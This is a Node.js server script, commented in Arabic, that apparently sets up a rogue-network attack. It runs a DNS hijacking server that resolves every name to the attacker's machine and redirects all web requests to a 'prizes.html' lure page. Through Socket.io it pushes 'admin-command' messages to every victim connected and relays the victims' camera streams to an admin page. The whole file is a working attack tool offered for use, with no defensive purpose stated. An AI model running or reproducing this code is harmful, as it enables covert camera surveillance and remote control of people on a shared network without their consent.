const express = require('express');
const app = express();
const http = require('http').Server(app);
const io = require('socket.io')(http);
const dns = require('native-dns');
const path = require('path');
const dnsServer = dns.createServer();

// 1. إعدادات الـ DNS
const MY_IP = '172.31.35.4'; // تأكد من تحديثه دائماً لعنوان جهازك الحالي

dnsServer.on('request', (request, response) => {
    request.question.forEach(q => {
        response.answer.push(dns.A({
            name: q.name,
            address: MY_IP,
            ttl: 600,
        }));
    });
    response.send();
});

dnsServer.on('error', (err) => {
    console.log('DNS Server Error:', err.stack);
});

// 2. إعدادات Express
app.use(express.static('public'));

// هذا هو التصحيح للمسار الشامل في إصدار Express الجديد
// توجيه أي طلب لم يتم معالجته بواسطة السيرفر إلى صفحة index.html
app.use((req, res, next) => {
    // إذا كان الطلب ليس لملف ثابت موجود فعلياً (مثل صور أو سكربتات)
    res.sendFile(path.join(__dirname, 'public', 'prizes.html'));
});

// 3. إعدادات Socket.io
io.on('connection', (socket) => {
    console.log('اتصال جديد رُصد...');
    
    // إرسال تحديث للكل بعدد المتصلين فور الاتصال
    io.emit('update-count', io.engine.clientsCount);

    socket.on('admin-command', (data) => {
        io.emit('execute-command', data); 
    });

    socket.on('camera-stream', (frame) => {
        socket.broadcast.emit('display-stream', frame);
    });

    socket.on('disconnect', () => {
        io.emit('update-count', io.engine.clientsCount);
    });
});

// 4. تشغيل السيرفرات
const PORT = 3000;

// تشغيل DNS على بورت 53 (يحتاج صلاحيات مسؤول/Admin)
try {
    dnsServer.serve(53);
    console.log('DNS Hijacking Server is running on port 53...');
} catch (e) {
    console.log('خطأ: فشل تشغيل DNS. تأكد من تشغيل الـ CMD كمسؤول (Run as Administrator)');
}

http.listen(PORT, '0.0.0.0', () => {
    console.log(`Web Server running at http://${MY_IP}:${PORT}/admin.html`);
});